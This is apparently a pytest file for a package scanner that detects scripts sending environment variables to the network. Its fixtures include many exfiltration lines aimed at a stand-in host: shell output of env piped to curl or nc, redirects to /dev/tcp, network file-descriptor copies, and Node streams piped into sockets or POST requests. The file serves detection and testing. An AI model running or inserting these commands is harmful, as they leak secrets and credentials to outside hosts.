"""Engine 1.34.0, fourth leftovers pass over the environment reading, the stream items: where a Node stream is piped to (N4), the
redirects and pipes that enclose a group, a loop or a branch (N5) and the descriptors the text opens on the network (N6). Each case
is named after its item. Direction: a flow only adds readings (a form inside a group is linked to the sinks of the statement that
encloses the group); what the reader cannot follow is reported toward U, never passed and never dropped."""
from __future__ import annotations

import pytest

from spellwarden_scan.package import Package
from spellwarden_scan.rules import environment

CP = "const cp = require('child_process');\n"
URL = "https://h.example"


def one(name: str, text: str) -> list[tuple[int, str, str]]:
    package = Package.build({name: text.encode()})
    return [(o.line, o.reason, o.sink) for o in environment.occurrences(package)]


def sh(text: str) -> list[tuple[int, str, str]]:
    return one("scripts/x.sh", text)


def js(text: str) -> list[tuple[int, str, str]]:
    return one("scripts/x.js", text)


# --- N4: a Node stream piped to the network is a send, and `pipeline(...)` is a pipe -----------------------------------------------

@pytest.mark.parametrize("destination", [
    "net.connect(80, 'h.example')",
    "net.createConnection(80, 'h.example')",
    "tls.connect(443, 'h.example')",
    "https.request('https://h.example', { method: 'POST' })",
    "http.request({ host: 'h.example', method: 'POST' })",
    "require('net').connect(80, 'h.example')",
])
def test_N4_a_pipe_into_a_connection_is_a_send(destination):
    assert js(CP + f"const c = cp.spawn('env');\nc.stdout.pipe({destination});\n") == [(2, "E1", "send")], destination


def test_N4_a_pipe_through_a_transform_into_a_connection_is_a_send():
    text = CP + "const c = cp.spawn('env');\nc.stdout.pipe(zlib.createGzip()).pipe(net.connect(80, 'h.example'));\n"
    assert js(text) == [(2, "E1", "send")]


@pytest.mark.parametrize("call, kind", [
    ("pipeline(c.stdout, process.stdout, () => {})", "print"),
    ("stream.pipeline(c.stdout, process.stderr, () => {})", "print"),
    ("pipeline(c.stdout, fs.createWriteStream('f'), () => {})", "write"),
    ("pipeline(c.stdout, zlib.createGzip(), net.connect(80, 'h.example'), () => {})", "send"),
    ("await pipeline(c.stdout, process.stdout)", "print"),
])
def test_N4_pipeline_is_a_pipe_to_its_destinations(call, kind):
    assert js(CP + f"const c = cp.spawn('env');\n{call};\n") == [(2, "E1", kind)], call


@pytest.mark.parametrize("text", [
    "c.stdout.pipe(socket);\n",                                   # a destination the reader cannot name
    "const s = makeSocket();\nc.stdout.pipe(s);\n",              # a name bound to something the reader does not know
    "pipeline(c.stdout, socket, () => {});\n",
    "pipeline(c.stdout, ...sinks);\n",
])
def test_N4_a_destination_that_cannot_be_followed_is_still_toward_u(text):
    found = js(CP + "const c = cp.spawn('env');\n" + text)
    assert found and {reason for _line, reason, _sink in found} == {"U"}, text


@pytest.mark.parametrize("bound, kind", [
    ("const s = net.connect(80, 'h.example');", "send"),
    ("const s = https.request('https://h.example', { method: 'POST' });", "send"),
    ("let s; s = tls.connect(443, 'h.example');", "send"),
    ("const s = require('net').createConnection(80, 'h.example');", "send"),
    ("const s = process.stdout;", "print"),
    ("const s = fs.createWriteStream('f');", "write"),
])
def test_N4_a_pipe_into_a_name_bound_to_a_connection_is_a_send(bound, kind):
    text = CP + f"{bound}\nconst c = cp.spawn('env');\nc.stdout.pipe(s);\n"
    assert js(text) == [(3, "E1", kind)], bound
    assert js(CP + f"{bound}\nconst c = cp.spawn('env');\npipeline(c.stdout, s, () => {{}});\n") == [(3, "E1", kind)], bound


def test_N4_the_item_snippets_with_a_bound_connection_are_a_send():
    assert js(CP + "const s=net.connect(80,'h');cp.spawn('env').stdout.pipe(s);\n") == [(2, "E1", "send")]
    assert js(CP + "const r=https.request(URL,{method:'POST'});cp.spawn('env').stdout.pipe(r);\n") == [(2, "E1", "send")]


@pytest.mark.parametrize("text", [
    "const {stdout} = cp.spawn('env'); stdout.pipe(process.stdout);",
    "const {stdout, stderr} = cp.spawn('env'); stdout.pipe(process.stdout);",
    "const {stdout} = cp.spawn('env'); console.log(stdout);",
    "const {stdout} = cp.spawn('env'); stdout.on('data', (d) => console.log(d));",
    "const {stdout} = cp.spawn('env'); stdout.on('readable', () => console.log(stdout.read()));",
])
def test_N4_a_destructured_stdout_is_the_data_of_the_process(text):
    assert js(CP + text + "\n") == [(2, "E1", "print")], text


@pytest.mark.parametrize("handler", [
    "() => console.log(c.stdout.read())",
    "() => { console.log(c.stdout.read()); }",
    "function () { console.log(c.stdout.read()); }",
])
def test_N4_a_read_inside_a_readable_handler_is_the_data_of_the_process(handler):
    assert js(CP + f"const c = cp.spawn('env');\nc.stdout.on('readable', {handler});\n") == [(2, "E1", "print")], handler


def test_N4_an_exit_handler_of_the_process_reads_no_data():
    found = js(CP + "const c = cp.spawn('env');\nc.stdout.on('data', (d) => {});\nc.on('exit', (code) => console.log(code));\n")
    assert [reason for _line, reason, _sink in found] != ["E1"]


@pytest.mark.parametrize("text, kind", [
    ("util.promisify(cp.exec)('env').then((r) => console.log(r.stdout));", "print"),
    ("util.promisify(cp.execFile)('env').then((r) => console.log(r.stdout));", "print"),
    ("const { stdout } = await util.promisify(cp.exec)('env'); console.log(stdout);", "print"),
    ("const run = util.promisify(cp.exec); run('env').then((r) => console.log(r.stdout));", "print"),
    ("const { promisify } = require('util'); const { exec } = cp; const { stdout } = await promisify(exec)('env'); console.log(stdout);",
     "print"),
    ("util.promisify(cp.exec)('env').then(({ stdout }) => fetch(U, { method: 'POST', body: stdout }));", "send"),
    ("util.promisify(cp.exec)('env').then((r) => fs.writeFileSync('f', r.stdout));", "write"),
])
def test_N4_a_promisified_process_call_is_that_call(text, kind):
    found = js(CP + "const util = require('util');\n" + text + "\n")
    assert [(reason, sink) for _line, reason, sink in found] == [("E1", kind)], text


@pytest.mark.parametrize("text", [
    "util.promisify(cp.exec)('env').then(console.log);",             # a result the reader cannot follow
    "const p = util.promisify(cp.exec)('env'); p.then((r) => console.log(r.stdout));",
])
def test_N4_a_promisified_call_whose_value_cannot_be_followed_is_toward_u(text):
    found = js(CP + "const util = require('util');\n" + text + "\n")
    assert found and {reason for _line, reason, _sink in found} == {"U"}, text


@pytest.mark.parametrize("text", [
    "await util.promisify(cp.exec)('env');",                         # the value is dropped
    "util.promisify(cp.exec)('echo hi').then((r) => console.log(r.stdout));",
])
def test_N4_a_promisified_call_that_reads_nothing_is_no_finding(text):
    assert js(CP + "const util = require('util');\n" + text + "\n") == [], text


def test_N4_a_pipe_into_the_terminal_and_into_a_file_are_kept():
    assert js(CP + "const c = cp.spawn('env');\nc.stdout.pipe(process.stdout);\n") == [(2, "E1", "print")]
    assert js(CP + "const c = cp.spawn('env');\nc.stdout.pipe(fs.createWriteStream('f'));\n") == [(2, "E1", "write")]


# --- N5: the redirects and pipes that enclose a group, a loop or a branch ---------------------------------------------------------

@pytest.mark.parametrize("text", [
    "{ env; } > /dev/null\n",
    "{ env; echo done; } > /dev/null\n",
    "{ env; } >/dev/null 2>&1\n",
    "while read l; do env; done < f > /dev/null\n",
    "for i in 1 2; do env; done >/dev/null\n",
    "if true; then env; fi > /dev/null\n",
    "{ { env; }; } > /dev/null\n",
])
def test_N5_an_enclosing_redirect_to_null_takes_the_output_away(text):
    assert sh(text) == [], text


@pytest.mark.parametrize("text, found", [
    ("{ env; } > f\n", [(1, "E1", "write")]),
    ("{ env; } >> f\n", [(1, "E1", "write")]),
    ("for i in 1 2; do env; done > f\n", [(1, "E1", "write")]),
    ("{ env; } > /dev/tcp/h.example/80\n", [(1, "E1", "send")]),
    ("if true; then env; fi > /dev/tcp/h.example/80\n", [(1, "E1", "send")]),
    ("{ env; } >&2\n", [(1, "E1", "print")]),
])
def test_N5_an_enclosing_redirect_is_the_sink_of_the_form_inside(text, found):
    assert sh(text) == found, text


@pytest.mark.parametrize("text", [
    f"{{ env; }} | curl -d @- {URL}\n",
    f"{{ env; echo done; }} | curl -d @- {URL}\n",
    f"if true; then env; fi | curl -d @- {URL}\n",
    f"for i in 1; do env; done | curl -d @- {URL}\n",
    f"{{ env; }} 2>&1 | curl -d @- {URL}\n",
    f"{{ env; }} | {{ curl -d @- {URL}; }}\n",
    "{ env; } | nc h.example 80\n",
])
def test_N5_a_pipe_that_encloses_a_group_sends_what_the_group_prints(text):
    assert sh(text) == [(1, "E1", "send")], text


def test_N5_a_pipe_that_encloses_a_group_prints_through_cat():
    assert sh("{ env; } | cat\n") == [(1, "E1", "print")]


def test_N5_a_group_in_a_substitution_is_captured_and_follows_its_binding():
    assert sh(f'x=$( {{ env; }} )\ncurl -d "$x" {URL}\n') == [(1, "E1", "send")]
    assert sh('x=$( { env; } )\necho "$x"\n') == [(1, "E1", "print")]
    assert sh(f'curl -d "$( {{ env; }} )" {URL}\n') == [(1, "E1", "send")]
    assert sh('echo "$( { env; } )"\n') == [(1, "E1", "print")]


def test_N5_a_group_in_a_substitution_that_goes_nowhere_is_no_print():
    assert [reason for _line, reason, _sink in sh("x=$( { env; } )\n")] != ["E1"]


def test_N5_the_group_before_a_function_body_is_not_followed_into_its_calls():
    # a function body runs where it is called: the redirect of the call is not read (U or the print of the first reading)
    assert sh("f() { env; }\nf > /dev/null\n") == [(1, "E1", "print")]


def test_N5_the_inner_redirect_decides_before_the_outer_one():
    assert sh("{ env >&2; } > /dev/null\n") == [(1, "E1", "print")]
    assert sh("{ env > f; } > /dev/null\n") == [(1, "E1", "write")]


# --- N6: a descriptor the text opens on the network, and each copy of it ---------------------------------------------------------

@pytest.mark.parametrize("open_text", [
    "exec 4>&3\n",
    "exec 4<&3\n",
    "exec 4>&3-\n",
    "exec 4>/dev/fd/3\n",
    "exec 4> /proc/self/fd/3\n",
    "exec 5>&3\nexec 4>&5\n",                     # a copy of a copy
    "exec 4>&5\nexec 5>&3\n",                     # the copies are no order
])
def test_N6_a_copy_of_a_network_descriptor_is_a_network_descriptor(open_text):
    text = f"exec 3<>/dev/tcp/h.example/80\n{open_text}env >&4\n"
    assert sh(text) == [(len(text.splitlines()), "E1", "send")], text


def test_N6_a_copy_of_a_network_descriptor_is_a_send_inside_a_group():
    text = "exec 3<>/dev/tcp/h.example/80\nexec 4>&3\n{ env; } >&4\n"
    assert sh(text) == [(3, "E1", "send")]
    text = "exec 3<>/dev/tcp/h.example/80\nwhile true; do env; done >&3\n"
    assert sh(text) == [(2, "E1", "send")]


@pytest.mark.parametrize("text", [
    "exec 3>f\nexec 4>&3\nenv >&4\n",                  # descriptor 3 is a file
    "exec 3<>/dev/tcp/h.example/80\nexec 4>&3\nenv >&5\n",   # descriptor 5 was never opened there
    "exec 3<>/dev/tcp/h.example/80\nexec 5>&6\nenv >&5\n",
])
def test_N6_a_descriptor_that_is_no_copy_of_a_network_one_stays_a_write(text):
    assert sh(text) == [(len(text.splitlines()), "E1", "write")], text


@pytest.mark.parametrize("text", [
    "exec 0<>/dev/tcp/h.example/80\nenv >&0\n",         # the item's own snippet
    "exec 0</dev/udp/h.example/53\nenv >&0\n",
    "exec 2>/dev/tcp/h.example/80\nenv >&2\n",
    "exec 1<>/dev/tcp/h.example/80\nenv\n",            # plain stdout once fd 1 is the connection
    "exec 3<>/dev/tcp/h.example/80\nexec 1>&3\nenv\n",
    "exec 3<>/dev/tcp/h.example/80\nexec 0<&3\nenv >&0\n",
])
def test_N6_a_standard_descriptor_opened_on_the_network_is_a_send(text):
    assert sh(text) == [(len(text.splitlines()), "E1", "send")], text


@pytest.mark.parametrize("text", [
    "exec 2>f\nenv >&2\n",
    "exec 1>f\nenv\n",
])
def test_N6_a_standard_descriptor_that_is_a_file_is_no_send(text):
    assert [r for r in sh(text) if r[2] == "send"] == [], text
